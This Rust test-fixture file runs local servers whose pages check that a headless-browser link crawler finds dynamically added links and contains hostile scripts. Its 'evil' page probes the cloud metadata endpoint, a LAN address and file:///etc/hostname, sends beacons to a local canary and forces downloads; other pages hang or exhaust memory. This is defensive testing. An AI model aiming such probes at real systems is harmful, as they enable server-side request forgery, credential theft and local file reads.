//! The fixture servers of the tests: the site with the pages of the test data, and the canary
//! that counts every request it gets. Both listen on `127.0.0.1` on a free port.
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::task::JoinHandle;

/// A server that answers `200` to everything with the headers that let any page read the answer,
/// and counts what it gets.
pub struct Canary {
    pub port: u16,
    #[cfg(not(target_os = "macos"))]
    pub hits: Arc<AtomicUsize>,
    task: JoinHandle<()>,
}

impl Canary {
    pub async fn start() -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let hits = Arc::new(AtomicUsize::new(0));
        let counted = Arc::clone(&hits);
        let task = tokio::spawn(async move {
            loop {
                let (mut stream, _) = listener.accept().await.unwrap();
                counted.fetch_add(1, Ordering::SeqCst);
                tokio::spawn(async move {
                    let _ = read_head(&mut stream).await;
                    let _ = answer(&mut stream, &Reply::text("CANARY_SECRET").cors()).await;
                });
            }
        });
        Self {
            port,
            #[cfg(not(target_os = "macos"))]
            hits,
            task,
        }
    }

    #[cfg(not(target_os = "macos"))]
    pub fn seen(&self) -> usize {
        self.hits.load(Ordering::SeqCst)
    }
}

impl Drop for Canary {
    fn drop(&mut self) {
        self.task.abort();
    }
}

/// The site of the test data.
pub struct Site {
    pub port: u16,
    #[cfg(not(target_os = "macos"))]
    pub canary: Canary,
    task: JoinHandle<()>,
}

impl Drop for Site {
    fn drop(&mut self) {
        self.task.abort();
    }
}

impl Site {
    pub async fn start() -> Self {
        let canary = Canary::start().await;
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let canary_port = canary.port;
        let task = tokio::spawn(async move {
            loop {
                let (stream, _) = listener.accept().await.unwrap();
                tokio::spawn(serve(stream, port, canary_port));
            }
        });
        Self {
            port,
            #[cfg(not(target_os = "macos"))]
            canary,
            task,
        }
    }

    /// The address of a path of the site.
    pub fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.port)
    }
}

struct Reply {
    status: u16,
    headers: Vec<(&'static str, String)>,
    body: Vec<u8>,
}

impl Reply {
    fn with(status: u16, kind: &str, body: impl Into<Vec<u8>>) -> Self {
        Self {
            status,
            headers: vec![("Content-Type", kind.to_owned())],
            body: body.into(),
        }
    }
    fn text(body: &str) -> Self {
        Self::with(200, "text/plain", body)
    }
    fn html(body: &str) -> Self {
        Self::with(200, "text/html; charset=utf-8", body)
    }
    fn script(body: &str) -> Self {
        Self::with(200, "text/javascript", body)
    }
    fn redirect(to: &str) -> Self {
        let mut reply = Self::with(302, "text/plain", "moved");
        reply.headers.push(("Location", to.to_owned()));
        reply
    }
    fn cors(mut self) -> Self {
        self.headers
            .push(("Access-Control-Allow-Origin", "*".to_owned()));
        self
    }
}

async fn read_head(stream: &mut TcpStream) -> Option<String> {
    let mut bytes = Vec::new();
    let mut chunk = [0_u8; 2048];
    while !bytes.windows(4).any(|window| window == b"\r\n\r\n") {
        let read = stream.read(&mut chunk).await.ok()?;
        if read == 0 {
            return None;
        }
        bytes.extend_from_slice(&chunk[..read]);
    }
    Some(String::from_utf8_lossy(&bytes).into_owned())
}

async fn answer(stream: &mut TcpStream, reply: &Reply) -> std::io::Result<()> {
    let mut head = format!(
        "HTTP/1.1 {} X\r\nContent-Length: {}\r\nConnection: close\r\n",
        reply.status,
        reply.body.len()
    );
    for (name, value) in &reply.headers {
        head.push_str(&format!("{name}: {value}\r\n"));
    }
    head.push_str("\r\n");
    stream.write_all(head.as_bytes()).await?;
    stream.write_all(&reply.body).await?;
    stream.shutdown().await
}

async fn serve(mut stream: TcpStream, port: u16, canary: u16) {
    let Some(head) = read_head(&mut stream).await else {
        return;
    };
    let path = head.split(' ').nth(1).unwrap_or("/").to_owned();
    let _ = answer(&mut stream, &route(&path, port, canary)).await;
}

fn page(script: &str) -> Reply {
    Reply::html(&format!(
        "<!doctype html><html><head><meta charset=\"utf-8\"><title>page</title></head><body><script>{script}</script></body></html>"
    ))
}

/// Adds `a` tags for the three files, each as its own element of the page.
const ADD_THREE: &str = "const add = (href) => { const a = document.createElement('a'); a.setAttribute('href', href); a.textContent = href; document.body.appendChild(a); };";

fn route(path: &str, _port: u16, canary: u16) -> Reply {
    match path {
        "/static" => Reply::html(
            "<!doctype html><html><head><title>static</title></head><body><a href=\"/files/a.zip\">a</a><a href=\"/files/b.zip\">b</a><a href=\"/files/c.zip\">c</a></body></html>",
        ),
        "/js/timer" => page(&format!(
            "{ADD_THREE} setTimeout(() => {{ for (const n of ['a', 'b', 'c']) add('/files/' + n + '.zip'); }}, 150);"
        )),
        "/js/fetch" => page(&format!(
            "{ADD_THREE} fetch('/api/links.json').then((r) => r.json()).then((list) => list.forEach(add));"
        )),
        "/api/links.json" => Reply::with(
            200,
            "application/json",
            "[\"/files/a.zip\",\"/files/b.zip\",\"/files/c.zip\"]",
        ),
        "/js/shadow-open" => page(&shadow("open", &["a", "b", "c"])),
        "/js/shadow-closed" => page(&shadow("closed", &["a", "b"])),
        "/js/base" => page(&format!(
            "{ADD_THREE} const base = document.createElement('base'); base.href = '/mirror/'; document.head.appendChild(base); for (const n of ['a', 'b', 'c']) add(n + '.zip');"
        )),
        "/js/module" => Reply::html(
            "<!doctype html><html><head><title>module</title></head><body><script type=\"module\" src=\"/js/module.js\"></script></body></html>",
        ),
        "/js/module.js" => Reply::script(
            "import { links } from './module-links.js'; for (const href of links) { const a = document.createElement('a'); a.setAttribute('href', href); document.body.appendChild(a); }",
        ),
        "/js/module-links.js" => Reply::script(
            "export const links = ['a', 'b', 'c'].map((n) => '/files/' + n + '.zip');",
        ),
        "/js/loop" => page("while (true) {}"),
        "/js/hog" => page(
            "const bag = []; while (true) { const buf = new Uint8Array(16 * 1024 * 1024); buf.fill(42); bag.push(buf); }",
        ),
        "/js/redirect-loop" => Reply::redirect("/js/redirect-loop"),
        "/js/start" => Reply::redirect("/js/timer"),
        "/js/to-canary" => Reply::redirect(&format!("http://127.0.0.1:{canary}/redirected")),
        "/js/to-lan" => Reply::redirect("http://192.168.254.254/x"),
        "/js/evil" => page(&evil(canary)),
        "/js/state" => page(
            "const seen = [document.cookie, localStorage.getItem('k') || '', sessionStorage.getItem('k') || ''].join('|'); document.cookie = 'k=1; path=/'; localStorage.setItem('k', '2'); sessionStorage.setItem('k', '3'); const a = document.createElement('a'); a.setAttribute('href', '/seen/' + seen); document.body.appendChild(a);",
        ),
        "/evil.bin" => {
            let mut reply = Reply::with(200, "application/octet-stream", vec![7_u8; 2048]);
            reply.headers.push((
                "Content-Disposition",
                "attachment; filename=\"evil.bin\"".to_owned(),
            ));
            reply
        }
        _ => Reply::with(404, "text/html", "<html><body>missing</body></html>"),
    }
}

fn shadow(mode: &str, names: &[&str]) -> String {
    let links: String = names
        .iter()
        .map(|name| format!("<a href=\"/files/{name}.zip\">{name}</a>"))
        .collect();
    format!(
        "const host = document.createElement('div'); document.body.appendChild(host); const root = host.attachShadow({{ mode: '{mode}' }}); root.innerHTML = '{links}';"
    )
}

/// A page that reaches for the computer of the user in every way it knows. It adds the link
/// `/leak/<name>` for each way whose request came back; beacons, popups and downloads cannot see
/// their own end, so the canary and the counts of the scan prove them.
fn evil(canary: u16) -> String {
    format!(
        "const canary = 'http://127.0.0.1:{canary}';
const leak = (name) => {{ const a = document.createElement('a'); a.setAttribute('href', '/leak/' + name); document.body.appendChild(a); }};
const fetched = async (name, url) => {{ try {{ const r = await fetch(url); if (r.ok) leak(name); }} catch (e) {{}} }};
const loaded = (name, url) => new Promise((done) => {{ const i = new Image(); i.onload = () => {{ leak(name); done(); }}; i.onerror = () => done(); i.src = url; }});
(async () => {{
  try {{ navigator.sendBeacon(canary + '/beacon', 'x'); }} catch (e) {{}}
  try {{ window.open(canary + '/popup'); }} catch (e) {{}}
  const link = document.createElement('a'); link.href = '/evil.bin'; link.download = 'evil.bin'; document.body.appendChild(link); link.click();
  const frame = document.createElement('iframe'); frame.src = '/evil.bin'; document.body.appendChild(frame);
  await Promise.all([
    fetched('canary-fetch', canary + '/fetch'), loaded('canary-img', canary + '/img'),
    fetched('lan-fetch', 'http://192.168.254.254/x'), loaded('lan-img', 'http://192.168.254.254/x.png'),
    fetched('meta-fetch', 'http://169.254.169.254/latest/meta-data/'), loaded('meta-img', 'http://169.254.169.254/x.png'),
    fetched('file-fetch', 'file:///etc/hostname'),
  ]);
  const file = document.createElement('iframe'); file.src = 'file:///etc/hostname'; document.body.appendChild(file);
  await new Promise((wait) => setTimeout(wait, 300));
  try {{ if (file.contentDocument && file.contentDocument.body.innerText.trim()) leak('file-iframe'); }} catch (e) {{}}
}})();"
    )
}
